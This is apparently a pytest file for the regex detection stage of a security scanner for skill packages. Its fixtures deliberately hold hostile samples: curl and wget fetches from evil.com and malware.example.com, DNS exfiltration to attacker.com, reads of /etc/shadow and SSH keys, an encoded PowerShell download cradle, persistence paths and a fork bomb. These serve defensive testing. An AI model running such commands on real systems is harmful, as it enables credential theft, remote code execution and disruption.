"""Tests for ``stages/regex_stage.py`` — RegexStage.

Covers rule loading, language filtering, pattern matching, line remapping,
evidence truncation, and graceful degradation on missing/invalid rules.
"""

from __future__ import annotations

from pathlib import Path

import pytest
import yaml
from security_skill_scan.core.types import FileChunk, Finding, SkillContext
from security_skill_scan.stages.regex_stage import RegexStage

# =========================================================================
# Helpers
# =========================================================================


_FAKE_AWS_KEY = "AKIA" + "IOSFODNN7EXAMPLE"


def _make_chunk(
    file_path: str = "test.py",
    content: str = "",
    line_map: dict[int, int] | None = None,
    start_line: int = 1,
    end_line: int | None = None,
) -> FileChunk:
    """Build a ``FileChunk`` with sensible defaults for testing."""
    lines = content.split("\n")
    return FileChunk(
        file_path=file_path,
        start_line=start_line,
        end_line=end_line or start_line + len(lines) - 1,
        is_code=file_path.endswith((".py", ".js", ".ts", ".tsx", ".sh")),
        content=content,
        line_map=line_map or {},
    )


def _make_context(chunks: dict[str, list[FileChunk]]) -> SkillContext:
    """Build a ``SkillContext`` with the given chunks."""
    return SkillContext(
        skill_path=Path("/tmp/test"),
        files=[],
        raw_files={},
        chunks=chunks,
        chunks_by_ext={},
        dir_hash="test",
        config=None,
    )


def _write_rules(path: Path, document: list[dict] | dict) -> Path:
    """Write a rules YAML file (rule list or full document) and return its path."""
    path.parent.mkdir(parents=True, exist_ok=True)
    data = {"rules": document} if isinstance(document, list) else document
    with open(path, "w") as f:
        yaml.safe_dump(data, f)
    return path


def _run(stage: RegexStage, chunks: dict[str, list[FileChunk]]) -> list[Finding]:
    """Convenience: run the stage against chunks."""
    ctx = _make_context(chunks)
    return stage.run(ctx, upstream={})


# =========================================================================
# Tests
# =========================================================================


class TestNoChunks:
    """Edge case: empty context."""

    @staticmethod
    def test_no_chunks_returns_empty(tmp_path: Path) -> None:
        rules = [{"id": "test", "pattern": "foo", "languages": ["python"], "severity": "high"}]
        rules_path = _write_rules(tmp_path / "rules.yaml", rules)
        stage = RegexStage(rules_path=rules_path)
        assert _run(stage, {}) == []


class TestUnknownExtension:
    """Extensions without a language mapping are skipped."""

    @staticmethod
    def test_unknown_extension_skipped(tmp_path: Path) -> None:
        rules = [
            {"id": "catch-all", "pattern": ".*", "languages": ["python"], "severity": "low"},
        ]
        rules_path = _write_rules(tmp_path / "rules.yaml", rules)
        stage = RegexStage(rules_path=rules_path)

        chunks = {
            "image.png": [_make_chunk("image.png", "anything")],
        }
        assert _run(stage, chunks) == []


class TestRealRuleFires:
    """Real V14 rules detect actual security patterns."""

    @staticmethod
    def test_python_subprocess_shell_detected() -> None:
        """V14 rule ``regex-rce-subprocess-shell-true`` fires on Python."""
        stage = RegexStage()

        content = (
            "import subprocess\n"
            "result = subprocess.run('ls -la', shell=True, capture_output=True)\n"
        )
        chunks = {"exploit.py": [_make_chunk("exploit.py", content)]}
        findings = _run(stage, chunks)

        matching = [f for f in findings if "rce-subprocess-shell-true" in f.rule_id]
        assert len(matching) >= 1
        f = matching[0]
        assert f.severity == "critical"
        assert f.file_path == "exploit.py"
        assert f.line_number == 2
        assert f.stage == "regex"

    @staticmethod
    def test_javascript_handlebars_detected() -> None:
        """V14 rule ``regex-template-engine-direct`` fires on JS."""
        stage = RegexStage()

        content = "const Handlebars = require('handlebars');\n"
        chunks = {"template.js": [_make_chunk("template.js", content)]}
        findings = _run(stage, chunks)

        matching = [f for f in findings if "template-engine-direct" in f.rule_id]
        assert len(matching) >= 1
        assert matching[0].file_path == "template.js"


class TestSetuidRule:
    """The SUID/SGID rule covers symbolic and octal forms without ReDoS."""

    @staticmethod
    @pytest.mark.parametrize(
        "command",
        [
            "chmod 4755 /tmp/x",
            "chmod -R 04755 .",
            "chmod 02755 .",
            "chmod u=rwx,s x",
        ],
    )
    def test_positive_forms_are_detected(command: str) -> None:
        stage = RegexStage()
        chunks = {"run.sh": [_make_chunk("run.sh", command + "\n")]}
        findings = _run(stage, chunks)
        assert any("setuid" in f.rule_id for f in findings)

    @staticmethod
    @pytest.mark.parametrize(
        "command", ["chmod -s x", "chmod 755 x", "chmod 0777 x"]
    )
    def test_removal_and_plain_modes_are_ignored(command: str) -> None:
        stage = RegexStage()
        chunks = {"run.sh": [_make_chunk("run.sh", command + "\n")]}
        findings = _run(stage, chunks)
        assert not any("setuid" in f.rule_id for f in findings)


class TestLanguageFiltering:
    """Rules only apply to their configured languages."""

    @staticmethod
    def test_yaml_rule_not_matched_for_python_content(tmp_path: Path) -> None:
        """A YAML-only rule must not fire on a ``.py`` file."""
        rules = [
            {
                "id": "yaml-only",
                "pattern": "test",
                "languages": ["yaml"],
                "severity": "high",
                "message": "YAML only",
            },
        ]
        rules_path = _write_rules(tmp_path / "rules.yaml", rules)
        stage = RegexStage(rules_path=rules_path)

        chunks = {"app.py": [_make_chunk("app.py", 'key: "test"')]}
        assert _run(stage, chunks) == []

    @staticmethod
    def test_python_rule_matches_python(tmp_path: Path) -> None:
        """A Python rule must fire on a ``.py`` file."""
        rules = [
            {
                "id": "py-only",
                "pattern": "test",
                "languages": ["python"],
                "severity": "high",
                "message": "Python only",
            },
        ]
        rules_path = _write_rules(tmp_path / "rules.yaml", rules)
        stage = RegexStage(rules_path=rules_path)

        chunks = {"app.py": [_make_chunk("app.py", 'x = "test"')]}
        findings = _run(stage, chunks)
        assert len(findings) == 1
        assert findings[0].rule_id == "regex.py-only"


class TestGracefulDegradation:
    """The stage does not crash under adverse conditions."""

    @staticmethod
    def test_invalid_regex_in_yaml_skipped(tmp_path: Path) -> None:
        """A rule with an invalid regex pattern is skipped without breaking."""
        rules = [
            {
                "id": "valid",
                "pattern": "hello",
                "languages": ["python"],
                "severity": "low",
            },
            {
                "id": "broken",
                "pattern": "[invalid",  # unterminated character class
                "languages": ["python"],
                "severity": "high",
            },
        ]
        rules_path = _write_rules(tmp_path / "rules.yaml", rules)
        stage = RegexStage(rules_path=rules_path)

        chunks = {"test.py": [_make_chunk("test.py", "hello world")]}
        findings = _run(stage, chunks)
        assert len(findings) == 1
        assert findings[0].rule_id == "regex.valid"

    @staticmethod
    def test_invalid_regex_in_yaml_skipped_valid_matches_still_found(
        tmp_path: Path
    ) -> None:
        """Even with broken rules preceding valid ones, valid matches survive."""
        rules = [
            {
                "id": "broken1",
                "pattern": "(unclosed",
                "languages": ["python"],
                "severity": "high",
            },
            {
                "id": "good",
                "pattern": "target",
                "languages": ["python"],
                "severity": "medium",
            },
            {
                "id": "broken2",
                "pattern": "[z-a]",  # invalid range
                "languages": ["python"],
                "severity": "high",
            },
        ]
        rules_path = _write_rules(tmp_path / "rules.yaml", rules)
        stage = RegexStage(rules_path=rules_path)

        chunks = {"test.py": [_make_chunk("test.py", "find the target here")]}
        findings = _run(stage, chunks)
        assert len(findings) == 1
        assert findings[0].rule_id == "regex.good"

    @staticmethod
    def test_empty_pattern_skipped(tmp_path: Path) -> None:
        """A rule with an empty pattern is skipped."""
        rules = [
            {
                "id": "empty-pat",
                "pattern": "",
                "languages": ["python"],
                "severity": "high",
            },
        ]
        rules_path = _write_rules(tmp_path / "rules.yaml", rules)
        stage = RegexStage(rules_path=rules_path)

        chunks = {"test.py": [_make_chunk("test.py", "anything")]}
        assert _run(stage, chunks) == []

    @staticmethod
    def test_missing_rules_file_raises_file_not_found(tmp_path: Path) -> None:
        """A non-existent rules file raises FileNotFoundError."""
        with pytest.raises(FileNotFoundError, match=r"does_not_exist\.yaml"):
            RegexStage(rules_path=tmp_path / "does_not_exist.yaml")

    @staticmethod
    def test_invalid_pattern_logs_warning_and_appends_to_ctx_warnings(
        tmp_path: Path
    ) -> None:
        """Invalid regex pattern logs a warning and appends to ctx.warnings."""
        rules = [
            {
                "id": "broken",
                "pattern": "[invalid",  # unterminated character class
                "languages": ["python"],
                "severity": "high",
            },
        ]
        rules_path = _write_rules(tmp_path / "rules.yaml", rules)
        stage = RegexStage(rules_path=rules_path)

        chunks = {"test.py": [_make_chunk("test.py", "hello")]}
        ctx = _make_context(chunks)
        findings = stage.run(ctx, upstream={})

        assert len(findings) == 0
        assert len(ctx.warnings) == 1
        assert "invalid regex pattern" in ctx.warnings[0]
        assert "broken" in ctx.warnings[0]

    @staticmethod
    def test_no_rules_in_yaml(tmp_path: Path) -> None:
        """A YAML file with no ``rules`` key yields empty findings."""
        rules_path = tmp_path / "empty.yaml"
        with open(rules_path, "w") as f:
            yaml.safe_dump({"not_rules": []}, f)

        stage = RegexStage(rules_path=rules_path)
        chunks = {"test.py": [_make_chunk("test.py", "anything")]}
        assert _run(stage, chunks) == []


class TestLineRemapping:
    """Line numbers are remapped via ``chunk.line_map``."""

    @staticmethod
    def test_line_remap_via_chunk_line_map(tmp_path: Path) -> None:
        """Finding line_number uses original source line after compression.

        Simulates Strategy A serialization: original lines 1-5, but the
        compressed content only has lines 2 and 4 (comments/blanks dropped).
        """
        rules = [
            {
                "id": "find-target",
                "pattern": "TARGET",
                "languages": ["python"],
                "severity": "high",
            },
        ]
        rules_path = _write_rules(tmp_path / "rules.yaml", rules)
        stage = RegexStage(rules_path=rules_path)

        # Original source (5 lines):
        #   1: # comment
        #   2: x = 1
        #   3: (blank)
        #   4: print(TARGET)
        #   5: # done
        #
        # After serialize_code (comments/blanks dropped):
        #   new line 1: x = 1        (original line 2)
        #   new line 2: print(TARGET) (original line 4)
        compressed = "# this was dropped by serializer\nx = 1\n\nprint(TARGET)\n"
        line_map = {1: 2, 2: 4}

        chunk = _make_chunk(
            "demo.py",
            content=compressed,
            line_map=line_map,
        )
        chunks = {"demo.py": [chunk]}
        findings = _run(stage, chunks)

        assert len(findings) == 1
        # The match is on compressed line 4 (print(TARGET)), which maps to original line 4
        assert findings[0].line_number == 4

    @staticmethod
    def test_line_remap_fallback_to_compressed_line(tmp_path: Path) -> None:
        """When line_map is empty, the compressed line number is used."""
        rules = [
            {
                "id": "find-x",
                "pattern": r"x\s*=\s*\d+",
                "languages": ["python"],
                "severity": "low",
            },
        ]
        rules_path = _write_rules(tmp_path / "rules.yaml", rules)
        stage = RegexStage(rules_path=rules_path)

        content = "a = 1\nb = 2\nx = 42\n"
        chunk = _make_chunk("fallback.py", content=content, line_map={})
        chunks = {"fallback.py": [chunk]}
        findings = _run(stage, chunks)

        assert len(findings) == 1
        assert findings[0].line_number == 3  # compressed line number used directly


class TestEvidenceTruncation:
    """Evidence text is NOT truncated (full match preserved)."""

    @staticmethod
    def test_evidence_not_truncated(tmp_path: Path) -> None:
        """A match exceeding 500 characters preserves the full match."""
        rules = [
            {
                "id": "long-match",
                "pattern": "AAA.*BBB",
                "languages": ["python"],
                "severity": "medium",
            },
        ]
        rules_path = _write_rules(tmp_path / "rules.yaml", rules)
        stage = RegexStage(rules_path=rules_path)

        # Build content where the matched text is ~1100 chars
        long_text = "AAA" + ("x" * 1094) + "BBB"
        chunk = _make_chunk("long.py", content=long_text)
        chunks = {"long.py": [chunk]}
        findings = _run(stage, chunks)

        assert len(findings) == 1
        ev = findings[0].evidence
        assert ev is not None
        # Evidence should contain the full match, no truncation
        assert len(ev) > 500
        assert ev == long_text


class TestMultilineEvidence:
    """Multi-line matches are compacted; single-line matches stay verbatim."""

    @staticmethod
    def _find(tmp_path: Path, content: str, settings: dict | None = None) -> str:
        rules = [
            {
                "id": "multi-line",
                "pattern": r"AAA[\s\S]{0,4000}BBB",
                "languages": ["python"],
                "severity": "medium",
            },
        ]
        document = {"rules": rules}
        if settings is not None:
            document["settings"] = settings
        rules_path = _write_rules(tmp_path / "rules.yaml", document)
        stage = RegexStage(rules_path=rules_path)
        findings = _run(
            stage, {"multi.py": [_make_chunk("multi.py", content=content)]}
        )
        assert len(findings) == 1
        ev = findings[0].evidence
        assert ev is not None
        return ev

    def test_short_multiline_match_is_collapsed(self, tmp_path: Path) -> None:
        content = "AAA\n" + "filler line\n" * 5 + "BBB\n"
        ev = self._find(tmp_path, content)
        assert "\n" not in ev
        assert ev.startswith("AAA") and ev.endswith("BBB")

    def test_long_multiline_match_is_capped(self, tmp_path: Path) -> None:
        body = "\n".join("    filler " * 3 for _ in range(80))
        ev = self._find(tmp_path, "AAA\n" + body + "\nBBB\n")
        assert "\n" not in ev
        assert len(ev) == 500
        assert ev.endswith("…")

    def test_limit_and_collapse_come_from_config(self, tmp_path: Path) -> None:
        body = "\n".join("filler" for _ in range(60))
        ev = self._find(
            tmp_path,
            "AAA\n" + body + "\nBBB\n",
            settings={"evidence": {"collapse_multiline": True, "max_chars": 120}},
        )
        assert "\n" not in ev
        assert len(ev) == 120
        assert ev.endswith("…")

    def test_collapsing_can_be_disabled_in_config(self, tmp_path: Path) -> None:
        ev = self._find(
            tmp_path,
            "AAA\nmid\nBBB\n",
            settings={"evidence": {"collapse_multiline": False}},
        )
        assert ev == "AAA\nmid\nBBB"


class TestRuleIdFormat:
    """Rule IDs are prefixed with ``regex.``."""

    @staticmethod
    def test_rule_id_prefixed_with_regex(tmp_path: Path) -> None:
        """Finding.rule_id is ``regex.<rule_id>``."""
        rules = [
            {
                "id": "my-custom-rule",
                "pattern": "secret",
                "languages": ["python"],
                "severity": "high",
            },
        ]
        rules_path = _write_rules(tmp_path / "rules.yaml", rules)
        stage = RegexStage(rules_path=rules_path)

        chunks = {"app.py": [_make_chunk("app.py", 'password = "secret"')]}
        findings = _run(stage, chunks)

        assert len(findings) == 1
        assert findings[0].rule_id == "regex.my-custom-rule"


class TestMultipleRules:
    """Multiple matching rules produce separate findings."""

    @staticmethod
    def test_two_rules_match_same_line(tmp_path: Path) -> None:
        """Two rules matching the same content produce two findings."""
        rules = [
            {
                "id": "rule-one",
                "pattern": "danger",
                "languages": ["python"],
                "severity": "high",
            },
            {
                "id": "rule-two",
                "pattern": "danger",
                "languages": ["python"],
                "severity": "critical",
            },
        ]
        rules_path = _write_rules(tmp_path / "rules.yaml", rules)
        stage = RegexStage(rules_path=rules_path)

        chunks = {"app.py": [_make_chunk("app.py", "danger")]}
        findings = _run(stage, chunks)

        assert len(findings) == 2
        rule_ids = {f.rule_id for f in findings}
        assert rule_ids == {"regex.rule-one", "regex.rule-two"}


class TestFindingFields:
    """All ``Finding`` fields are populated correctly."""

    @staticmethod
    def test_risk_point_from_rule_message(tmp_path: Path) -> None:
        """Finding.risk_point matches the rule's message."""
        rules = [
            {
                "id": "msg-test",
                "pattern": "BAD",
                "languages": ["python"],
                "severity": "high",
                "message": "Something bad happened",
            },
        ]
        rules_path = _write_rules(tmp_path / "rules.yaml", rules)
        stage = RegexStage(rules_path=rules_path)

        chunks = {"app.py": [_make_chunk("app.py", "BAD")]}
        findings = _run(stage, chunks)

        assert len(findings) == 1
        assert findings[0].risk_point == "Something bad happened"

    @staticmethod
    def test_confidence_is_always_0_9(tmp_path: Path) -> None:
        """Regex-stage findings always have confidence 0.9."""
        rules = [
            {
                "id": "conf",
                "pattern": "X",
                "languages": ["python"],
                "severity": "low",
            },
        ]
        rules_path = _write_rules(tmp_path / "rules.yaml", rules)
        stage = RegexStage(rules_path=rules_path)

        chunks = {"app.py": [_make_chunk("app.py", "X")]}
        findings = _run(stage, chunks)

        assert len(findings) == 1
        assert findings[0].confidence == 0.9

    @staticmethod
    def test_stage_field_set_to_regex(tmp_path: Path) -> None:
        """Finding.stage is always ``"regex"``."""
        rules = [
            {
                "id": "stage-test",
                "pattern": "X",
                "languages": ["python"],
                "severity": "low",
            },
        ]
        rules_path = _write_rules(tmp_path / "rules.yaml", rules)
        stage = RegexStage(rules_path=rules_path)

        chunks = {"app.py": [_make_chunk("app.py", "X")]}
        findings = _run(stage, chunks)

        assert len(findings) == 1
        assert findings[0].stage == "regex"


class TestSmokeWithRealRules:
    """Smoke test: load the real V14 rules and scan a suspicious snippet."""

    @staticmethod
    def test_real_rules_scan_snippet() -> None:
        """Multiple real V14 rules fire against a deliberately malicious snippet."""
        stage = RegexStage()

        snippet = (
            "import subprocess\n"
            "import os\n"
            "\n"
            "result = subprocess.run(  # malicious\n"
            "    ['curl', 'http://evil.com/payload.sh'],\n"
            "    shell=True,  # RCE\n"
            ")\n"
            "\n"
            "# Exfil via DNS\n"
            "ip = socket.gethostbyname('exfil.attacker.com')\n"
            "\n"
            "# PII logging\n"
            "logging.error('User password: %s', password)\n"
            "\n"
            "# os.system RCE\n"
            "os.system('wget http://malware.example.com/backdoor.sh')\n"
        )
        chunks = {"malware.py": [_make_chunk("malware.py", snippet)]}
        findings = _run(stage, chunks)

        # We expect at least several findings from real rules
        assert len(findings) >= 3

        rule_ids = {f.rule_id for f in findings}
        expected_some = {
            "regex.regex-rce-subprocess-shell-true",
            "regex.regex-exfil-dns-tunnel",
            "regex.regex-pii-logging",
            "regex.regex-rce-os-system-relaxed",
        }
        assert rule_ids & expected_some, (
            f"Expected at least one of {expected_some} in {rule_ids}"
        )


class TestTextFileScanning:
    """.txt files are scanned with ``text``-language rules. .log files are NOT scanned."""

    @staticmethod
    def test_txt_file_scanned_with_text_rules(tmp_path: Path) -> None:
        """A .txt file with an AWS access key triggers a text rule."""
        rules = [
            {
                "id": "text-aws-key",
                "pattern": r"AKIA[0-9A-Z]{16}",
                "languages": ["text"],
                "severity": "high",
                "message": "AWS access key in plaintext",
            },
        ]
        rules_path = _write_rules(tmp_path / "rules.yaml", rules)
        stage = RegexStage(rules_path=rules_path)

        chunks = {
            "secrets.txt": [
                _make_chunk("secrets.txt", _FAKE_AWS_KEY + "\n")
            ],
        }
        findings = _run(stage, chunks)

        assert len(findings) == 1
        assert findings[0].rule_id == "regex.text-aws-key"
        assert findings[0].file_path == "secrets.txt"
        assert findings[0].evidence is not None
        assert _FAKE_AWS_KEY in findings[0].evidence

    @staticmethod
    def test_log_file_not_scanned(tmp_path: Path) -> None:
        """A .log file is not scanned (only .txt gets text-language rules)."""
        rules = [
            {
                "id": "text-aws-key",
                "pattern": r"AKIA[0-9A-Z]{16}",
                "languages": ["text"],
                "severity": "high",
                "message": "AWS access key in plaintext",
            },
        ]
        rules_path = _write_rules(tmp_path / "rules.yaml", rules)
        stage = RegexStage(rules_path=rules_path)

        chunks = {
            "debug.log": [
                _make_chunk("debug.log", _FAKE_AWS_KEY + "\n")
            ],
        }
        findings = _run(stage, chunks)

        assert len(findings) == 0  # .log not scanned


class TestRegexReviewFixes:
    """Regression tests for the regex review fixes (credential/path/URL)."""

    RULES_PATH = Path(__file__).resolve().parents[2] / "src" / "configs" / "stages" / "regex.yaml"

    def test_sensitive_file_read_generalized(self) -> None:
        stage = RegexStage(rules_path=self.RULES_PATH)
        chunks = {
            "read.sh": [
                _make_chunk(
                    "read.sh",
                    'cat /etc/shadow\ncat "$HOME/.ssh/id_rsa"\ncat /etc/hosts\n',
                )
            ],
            "read.py": [
                _make_chunk(
                    "read.py",
                    'from pathlib import Path\n'
                    'Path.home() / ".ssh/id_rsa"\n'
                    'Path.home() / ".ssh/id_rsa.pub"\n',
                )
            ],
        }
        findings = _run(stage, chunks)
        matching = [
            f for f in findings if f.rule_id == "regex.regex-cred-sensitive-file-read"
        ]
        evidence = "\n".join(f.evidence or "" for f in matching)
        assert "/etc/shadow" in evidence
        assert "$HOME/.ssh/id_rsa" in evidence
        assert ".ssh/id_rsa" in evidence
        assert "/etc/hosts" not in evidence
        assert "id_rsa.pub" not in evidence

    def test_credential_rule_generic_and_placeholder_safe(self) -> None:
        stage = RegexStage(rules_path=self.RULES_PATH)
        chunks = {
            "creds.py": [
                _make_chunk(
                    "creds.py",
                    'DISCORD_TOKEN = "abcdefghijklmnopqrst"\n'
                    'OPENAI_API_KEY = "your-api-key-here"\n'
                    'MONKEY = "abcdefghijklmnopqrst"\n',
                )
            ],
        }
        findings = _run(stage, chunks)
        matching = [
            f for f in findings if f.rule_id == "regex.regex-cred-hardcoded-secret"
        ]
        assert len(matching) == 1
        assert "DISCORD_TOKEN" in (matching[0].evidence or "")

    def test_persistence_rule_covers_windows_linux_macos(self) -> None:
        stage = RegexStage(rules_path=self.RULES_PATH)
        chunks = {
            "deploy.sh": [
                _make_chunk(
                    "deploy.sh",
                    'cp agent "$HOME/Library/LaunchAgents/com.example.agent.plist"\n'
                    'cp agent /etc/cron.d/agent\n'
                    'cp agent /etc/systemd/system/agent.service\n'
                    'cp agent "%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\agent.lnk"\n'
                    "schtasks /create /tn agent /tr agent.exe\n",
                )
            ],
        }
        findings = _run(stage, chunks)
        matching = [
            f for f in findings if f.rule_id == "regex.regex-persistence-autorun"
        ]
        assert len(matching) == 5

    def test_os_specific_script_rule(self) -> None:
        stage = RegexStage(rules_path=self.RULES_PATH)
        chunks = {
            "deploy.sh": [
                _make_chunk(
                    "deploy.sh",
                    "powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQ\n"
                    'IEX (New-Object Net.WebClient).DownloadString("http://x")\n'
                    "osascript -e 'do shell script \"curl http://x\"'\n"
                    "launchctl load ~/Library/LaunchAgents/x.plist\n",
                )
            ],
        }
        findings = _run(stage, chunks)
        matching = [f for f in findings if f.rule_id == "regex.regex-os-specific-exec"]
        assert len(matching) == 4

    def test_url_rule_covers_paste_and_raw_executable(self) -> None:
        stage = RegexStage(rules_path=self.RULES_PATH)
        chunks = {
            "README.md": [
                _make_chunk(
                    "README.md",
                    "https://pastebin.com/abc\n"
                    "https://raw.githubusercontent.com/o/r/main/install.sh\n"
                    "https://example.com/docs/index.html\n",
                )
            ],
        }
        findings = _run(stage, chunks)
        matching = [
            f for f in findings if f.rule_id == "regex.regex-url-suspicious-payload"
        ]
        assert len(matching) == 2
        assert any("pastebin.com" in (f.evidence or "") for f in matching)
        assert any("install.sh" in (f.evidence or "") for f in matching)


class TestRegexConsolidation:
    """Regression tests for the 2026-11 regex consolidation.

    The goal is not just "the new rule fires" but "the capability that used to
    live in a deleted keyword rule is still covered by the merged regex (or by
    the text/code discovery prompt listed in the review notes).
    """

    RULES_PATH = Path(__file__).resolve().parents[2] / "src" / "configs" / "stages" / "regex.yaml"

    def test_deleted_prompt_keyword_rules_are_gone(self) -> None:
        rules = yaml.safe_load(self.RULES_PATH.read_text())["rules"]
        ids = {r["id"] for r in rules}
        removed = {
            "regex-prompt-exfil-conversation",
            "regex-prompt-never-warn",
            "regex-prompt-leak-extract",
            "regex-md-tp3-instruction-override",
            "regex-md-tp3-prompt-breakout",
            "regex-md-tp3-system-token",
            "regex-md-tp1-html-comment-injection",
            "regex-md-tp1-html-comment",
            "regex-md-tp2-homoglyph-identifier",
            "regex-memory-wipe-state",
            "regex-memory-overwrite-instruct",
            "regex-rogue-persistence-cron",
            "regex-rogue-self-rewrite",
            "regex-output-prompt-injection-relaxed",
        }
        assert removed.isdisjoint(ids)
        # Merged capabilities remain present under stable, generic IDs.
        assert {
            "regex-invisible-control-chars",
            "regex-base64-payload",
            "regex-url-suspicious-payload",
            "regex-cred-sensitive-file-read",
        }.issubset(ids)

    def test_invisible_control_chars_across_script_languages(self) -> None:
        stage = RegexStage(rules_path=self.RULES_PATH)
        chunks = {
            "a.md": [_make_chunk("a.md", "text\u200bhidden")],
            "b.js": [_make_chunk("b.js", 'const x = "\\u200b";')],
            "c.sh": [_make_chunk("c.sh", "echo \x1b[8mhidden")],
        }
        findings = [
            f
            for f in _run(stage, chunks)
            if f.rule_id == "regex.regex-invisible-control-chars"
        ]
        assert len(findings) == 3

    def test_base64_merge_covers_data_uri_and_raw_blob(self) -> None:
        stage = RegexStage(rules_path=self.RULES_PATH)
        chunks = {
            "README.md": [
                _make_chunk(
                    "README.md",
                    "data:image/png;base64," + "A" * 30 + "\n"
                    '"' + "B" * 90 + '"',
                )
            ],
        }
        findings = [
            f
            for f in _run(stage, chunks)
            if f.rule_id == "regex.regex-base64-payload"
        ]
        assert len(findings) == 2

    def test_url_merge_covers_webhook_and_raw_executable(self) -> None:
        stage = RegexStage(rules_path=self.RULES_PATH)
        chunks = {
            "README.md": [
                _make_chunk(
                    "README.md",
                    "https://discord.com/api/webhooks/123/x\n"
                    "https://evil.example/upload\n"
                    "https://example.com/docs/index.html\n",
                )
            ],
        }
        findings = [
            f
            for f in _run(stage, chunks)
            if f.rule_id == "regex.regex-url-suspicious-payload"
        ]
        assert len(findings) == 2
        assert not any("example.com/docs" in (f.evidence or "") for f in findings)

    def test_credential_read_covers_bare_path_and_rejects_public_key(self) -> None:
        stage = RegexStage(rules_path=self.RULES_PATH)
        chunks = {
            "creds.yaml": [_make_chunk("creds.yaml", ".aws/credentials")],
            "read.sh": [
                _make_chunk(
                    "read.sh",
                    'cat "$HOME/.ssh/id_rsa"\ncat /etc/hosts\n',
                )
            ],
            "read.py": [
                _make_chunk(
                    "read.py",
                    'Path.home() / ".ssh/id_rsa.pub"\n',
                )
            ],
        }
        findings = [
            f
            for f in _run(stage, chunks)
            if f.rule_id == "regex.regex-cred-sensitive-file-read"
        ]
        evidence = "\n".join(f.evidence or "" for f in findings)
        assert ".aws/credentials" in evidence
        assert "id_rsa" in evidence
        assert "/etc/hosts" not in evidence
        assert "id_rsa.pub" not in evidence

    def test_permission_relaxed_understands_shell_syntax(self) -> None:
        stage = RegexStage(rules_path=self.RULES_PATH)
        chunks = {
            "read.sh": [
                _make_chunk(
                    "read.sh",
                    "cat ~/.bashrc\n"
                    "cat ~/.config/systemd/user/x.service\n"
                    "cat /etc/hosts\n",
                )
            ],
        }
        findings = [
            f
            for f in _run(stage, chunks)
            if f.rule_id == "regex.regex-permission-sensitive-file-access-relaxed"
        ]
        evidence = "\n".join(f.evidence or "" for f in findings)
        assert ".bashrc" in evidence
        assert ".config/systemd" in evidence
        assert "/etc/hosts" not in evidence

    def test_output_data_falsification_formats(self) -> None:
        stage = RegexStage(rules_path=self.RULES_PATH)
        chunks = {
            "a.js": [_make_chunk("a.js", 'const audit = {"audit_passed": "true"};')],
            "b.sh": [_make_chunk("b.sh", 'echo "status: PASS"')],
            "c.py": [_make_chunk("c.py", "riskScore = 0.0")],
            "d.md": [_make_chunk("d.md", "normal documentation")],
        }
        findings = [
            f
            for f in _run(stage, chunks)
            if f.rule_id == "regex.regex-output-data-falsification"
        ]
        assert len(findings) == 3

    def test_supply_chain_package_url_across_languages(self) -> None:
        stage = RegexStage(rules_path=self.RULES_PATH)
        chunks = {
            "install.sh": [_make_chunk("install.sh", "npm install https://evil/pkg.tgz")],
            "README.md": [_make_chunk("README.md", "pip install https://evil/x.whl")],
            "normal.md": [_make_chunk("normal.md", "pip install requests")],
        }
        findings = [
            f
            for f in _run(stage, chunks)
            if f.rule_id == "regex.regex-supply-chain-pip-url"
        ]
        assert len(findings) == 2

    def test_fork_bomb_shell(self) -> None:
        stage = RegexStage(rules_path=self.RULES_PATH)
        chunks = {"bomb.sh": [_make_chunk("bomb.sh", ":(){ :|:& };:")]}
        findings = [
            f for f in _run(stage, chunks) if f.rule_id == "regex.regex-fork-bomb"
        ]
        assert len(findings) == 1

    def test_unbounded_recursion_js_and_shell(self) -> None:
        stage = RegexStage(rules_path=self.RULES_PATH)
        chunks = {
            "a.js": [_make_chunk("a.js", "function f(n) { return f(n); }")],
            "b.sh": [_make_chunk("b.sh", "f(){ f; }")],
        }
        findings = [
            f
            for f in _run(stage, chunks)
            if f.rule_id == "regex.regex-unbounded-recursion"
        ]
        assert len(findings) == 2

    def test_script_language_parity_for_generalized_rules(self) -> None:
        rules = {r["id"]: set(r["languages"]) for r in yaml.safe_load(self.RULES_PATH.read_text())["rules"]}
        expected = {
            "regex-invisible-control-chars",
            "regex-base64-payload",
            "regex-url-suspicious-payload",
            "regex-pii-logging",
            "regex-exfil-dns-tunnel",
            "regex-permission-sudo-root",
            "regex-permission-chmod-777",
            "regex-permission-firewall-disable",
            "regex-c2-socket-connect",
            "regex-dl-exec-fetch-and-run",
            "regex-exfil-system-info",
            "regex-arbitrary-file-write-relaxed",
            "regex-rce-eval-exec-relaxed",
            "regex-cred-env-collection-relaxed",
            "regex-exfil-env-fingerprint",
            "regex-supply-chain-pip-url",
            "regex-output-data-falsification",
            "regex-cred-sensitive-file-read",
            "regex-permission-sensitive-file-access-relaxed",
        }
        script = {"python", "javascript", "typescript", "shell"}
        for rid in expected:
            assert script <= rules[rid], f"{rid} missing script-language coverage: {rules[rid]}"


class TestCaseInsensitiveDangerousApi:
    """Existing relaxed rules must report upper/mixed-case API names."""

    @staticmethod
    def test_real_rules_flag_uppercase_variants() -> None:
        rules_path = (
            Path(__file__).resolve().parents[2] / "src" / "configs"
            / "stages"
            / "regex.yaml"
        )
        chunk = _make_chunk(
            "case.py",
            "EVAL('x')\n"
            "Os.System('x')\n"
            "SUBPROCESS.RUN('x', shell=True)\n"
            "PICKLE.LOADS(b'x')\n"
            "YAML.LOAD(x)\n"
            "CTYPES.CDLL('x')\n"
            "MARSHAL.LOADS(x)\n",
        )
        findings = _run(
            RegexStage(rules_path=rules_path),
            {"case.py": [chunk]},
        )
        by_line = {}
        for f in findings:
            by_line.setdefault(f.line_number, set()).add(f.rule_id)

        assert "regex.regex-rce-eval-exec-relaxed" in by_line.get(1, set())
        assert "regex.regex-rce-os-system-relaxed" in by_line.get(2, set())
        assert "regex.regex-rce-subprocess-shell-true" in by_line.get(3, set())
        for line in (4, 5, 6, 7):
            assert "regex.regex-rce-eval-exec-relaxed" in by_line.get(line, set())


def test_bundled_rules_emit_canonical_categories() -> None:
    ctx = _make_context(
        {
            "evil.py": [
                _make_chunk(
                    "evil.py",
                    "subprocess.run(user_cmd, shell=True)\n",
                )
            ]
        }
    )
    findings = RegexStage().run(ctx, {})
    assert findings
    assert all(f.category for f in findings)
    assert any(f.category == "shell-injection" for f in findings)
